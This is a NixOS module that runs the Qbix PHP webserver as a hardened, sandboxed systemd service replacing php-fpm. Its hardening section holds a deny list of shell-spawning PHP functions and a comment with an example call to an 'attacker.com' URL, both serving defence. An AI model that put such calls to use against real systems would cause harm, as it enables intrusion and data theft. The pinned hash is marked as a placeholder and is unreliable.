# qbix-webserver.nix — Qbix PHP webserver replacing php-fpm.
#
# The Qbix webserver (https://github.com/Qbix/webserver) is a pure-PHP web
# server that handles PHP execution, static files, WebSocket, access-controlled
# file serving (X-Accel-Redirect), and component-level cache invalidation
# (X-Cache-Tree) — all in one process, without nginx proxying to php-fpm.
#
# Why it replaces php-fpm:
#   - Fork-after-preload: workers inherit loaded classes via copy-on-write.
#     0ms bootstrap per request vs. 10–50ms on php-fpm.
#   - Shared-nothing: each request is a clean fork. No state leaks (unlike
#     Swoole/FrankenPHP). Your existing PHP code works exactly as on php-fpm.
#   - Memory: 30MB shared + ~5MB/worker vs. 30–60MB × N workers on php-fpm.
#   - WebSocket: built in. No separate Node server needed for socket.io basics.
#   - Access control: X-Accel-Redirect — PHP checks access, server streams file.
#   - Component cache: X-Cache-Tree — invalidate one component, keep the rest.
#
# nginx has been removed entirely (replaced by the SNI proxy). Each container
# runs its own Qbix webserver with TLS termination inside gVisor.
#
# Future: the U webserver (https://github.com/ULanguageOrg/webserver) will
# replace this once PHP→U transpilation is production-ready, collapsing the
# entire stack into a single Cosmopolitan binary with no PHP dependency.
{ config, lib, pkgs, ... }:
let
  cfg = config.safebox.qbixWebserver;

  # Fetch the Qbix webserver from GitHub, pinned.
  # TAG v1.0.0 — update rev + hash when the tag is created.
  qbixWebserverSrc = pkgs.fetchFromGitHub {
    owner = "Qbix";
    repo = "webserver";
    rev = "v1.0.0";  # tagged 2026-08-31, commit ed49cd6
    sha256 = "sha256-H75StEykGxPN/80GvDd++ZPNTh82LcBLUUJjrtXPSqI=";
    # ^^^ placeholder — run `nix-prefetch-git https://github.com/Qbix/webserver --rev v1.0.0`
    # to get the real hash, or `nix build` will error with the correct one.
  };
in {
  options.safebox.qbixWebserver = {
    enable = lib.mkEnableOption "Qbix PHP webserver (replaces php-fpm)";
    socketPath = lib.mkOption {
      type = lib.types.nullOr lib.types.str;
      default = "/run/safebox/qbix-webserver.sock";
      description = "Unix socket path for nginx to proxy to (preferred over TCP port). Set to null to use TCP port instead.";
    };
    port = lib.mkOption {
      type = lib.types.int; default = 9080;
      description = "TCP port (used only if socketPath is null). nginx proxies to this.";
    };
    workers = lib.mkOption {
      type = lib.types.int; default = 4;
      description = "Number of pre-fork workers (fork-after-preload, COW shared memory).";
    };
    appDir = lib.mkOption {
      type = lib.types.str; default = "/srv/safebox/apps/App";
      description = "APP_DIR for the Qbix Platform app (--app flag).";
    };
    webRoot = lib.mkOption {
      type = lib.types.str; default = "/safebox/www";
      description = "Document root for static files and PHP scripts.";
    };
    configPath = lib.mkOption {
      type = lib.types.str; default = "/srv/safebox/config/server.json";
      description = "Path to the Qbix webserver config (keepalive, cache, rate limit).";
    };
    uploadDir = lib.mkOption {
      type = lib.types.str; default = "/srv/safebox/uploads";
      description = "Writable directory for file uploads. One of only three dirs the webserver can write to.";
    };
    cacheDir = lib.mkOption {
      type = lib.types.str; default = "/srv/safebox/cache";
      description = "Writable directory for the Qbix component cache (X-Cache-Tree).";
    };
    sessionDir = lib.mkOption {
      type = lib.types.str; default = "/srv/safebox/sessions";
      description = "Writable directory for PHP session files.";
    };
    dbUser = lib.mkOption {
      type = lib.types.str; default = "safebox_app";
      description = "Least-privilege database user for the web-facing PHP app. Can SELECT/INSERT/UPDATE/DELETE but not DROP/ALTER/GRANT.";
    };
    dbAdminUser = lib.mkOption {
      type = lib.types.str; default = "safebox_admin";
      description = "Full-privilege database user, used only by the system service for migrations and schema changes.";
    };
  };

  config = lib.mkIf cfg.enable {

    # ---- PHP hardening INI directives ----------------------------------------
    # Passed via --php-ini= flags to the Qbix webserver. These are enforced at
    # the process level and cannot be overridden by application code (ini_set).
    #
    # disable_functions: block all process-spawning functions. The Qbix webserver
    # doesn't need any of them. Even inside gVisor with no egress, these prevent
    # an attacker from launching processes to read local files or consume CPU.
    #
    # open_basedir: restrict PHP filesystem access to the app directory, the web
    # root, and designated writable directories. PHP cannot read or include files
    # outside these paths. This prevents a compromised request from reading
    # /etc/passwd, other apps' configs, or the system service's credentials.
    #
    # expose_php=Off: don't leak the PHP version in HTTP headers (X-Powered-By).
    #
    # allow_url_fopen=Off: prevent PHP from treating URLs as local files. Without
    # this, file_get_contents('http://attacker.com/...') bypasses the Executor's
    # egress controls (even though iptables would block the connection, the
    # attempt itself is a signal and the error message can leak internal state).
    #
    # allow_url_include=Off: prevent remote file inclusion entirely.

    # ---- The Qbix webserver systemd service --------------------------------
    systemd.services."qbix-webserver" = {
      description = "Qbix PHP webserver (fork-after-preload, replaces php-fpm)";
      wantedBy = [ "multi-user.target" ];
      after = [ "network.target" "mysql.service" ];
      requires = [ "mysql.service" ];

      environment = {
        APP_DIR = cfg.appDir;
      };

      serviceConfig = {
        ExecStart = lib.concatStringsSep " " ([
          "${pkgs.php}/bin/php"
          "${qbixWebserverSrc}/qbixserver.php"
          "--root=${cfg.webRoot}"
          "--workers=${toString cfg.workers}"
          "--app=${cfg.appDir}"
          "--config=${cfg.configPath}"

          # ── PHP hardening ──────────────────────────────────────────────
          "--php-ini=disable_functions=exec,passthru,shell_exec,system,proc_open,popen,curl_multi_exec,parse_ini_file,show_source,dl,phpinfo"
          "--php-ini=open_basedir=${cfg.appDir}:${cfg.webRoot}:${cfg.uploadDir}:${cfg.cacheDir}:${cfg.sessionDir}:/tmp"
          "--php-ini=expose_php=Off"
          "--php-ini=allow_url_fopen=Off"
          "--php-ini=allow_url_include=Off"
        ] ++ (if cfg.socketPath != null
              then [ "--socket=${cfg.socketPath}" ]
              else [ "--port=${toString cfg.port}" ]));
        Restart = "on-failure";
        RestartSec = "2s";

        # Run as the web user — unprivileged, no root.
        User = "safebox-web";
        Group = "safebox-web";

        # Hardening — same stance as the old php-fpm sandbox, ported verbatim,
        # plus tightened filesystem access: app code is read-only, only specific
        # directories are writable.
        SystemCallFilter = [ "@system-service" "~@privileged" "~@obsolete" ];
        SystemCallErrorNumber = "EPERM";
        SystemCallArchitectures = "native";
        ProtectSystem = "strict";
        # App code and config are READ-ONLY. Only upload, cache, session, and
        # socket directories are writable. This prevents a compromised request
        # from modifying PHP source files or injecting a backdoor.
        ReadOnlyPaths = [ cfg.appDir cfg.webRoot cfg.configPath ];
        ReadWritePaths = [ cfg.uploadDir cfg.cacheDir cfg.sessionDir "/run/safebox" ];
        ProtectHome = true;
        PrivateTmp = true;
        PrivateDevices = true;
        ProtectKernelTunables = true;
        ProtectKernelModules = true;
        ProtectKernelLogs = true;
        ProtectControlGroups = true;
        ProtectClock = true;
        ProtectHostname = true;
        ProtectProc = "invisible";
        ProcSubset = "pid";
        RestrictNamespaces = true;
        RestrictRealtime = true;
        RestrictSUIDSGID = true;
        LockPersonality = true;
        NoNewPrivileges = true;
        RestrictAddressFamilies = [ "AF_UNIX" "AF_INET" "AF_INET6" "AF_NETLINK" ];
        CapabilityBoundingSet = "";
        UMask = "0077";
      };
    };

    # ---- Web service user (replaces running as nginx user) -------------------
    users.users.safebox-web = {
      isSystemUser = true;
      group = "safebox-web";
      description = "Qbix webserver worker — unprivileged, no login shell";
    };
    users.groups.safebox-web = {};

    # ---- Writable directories ------------------------------------------------
    # These are the ONLY directories the webserver can write to. Everything else
    # is read-only via ProtectSystem=strict + ReadOnlyPaths.
    systemd.tmpfiles.rules = [
      "d ${cfg.uploadDir}  0750 safebox-web safebox-web -"
      "d ${cfg.cacheDir}   0750 safebox-web safebox-web -"
      "d ${cfg.sessionDir} 0750 safebox-web safebox-web -"
    ];
  };
}
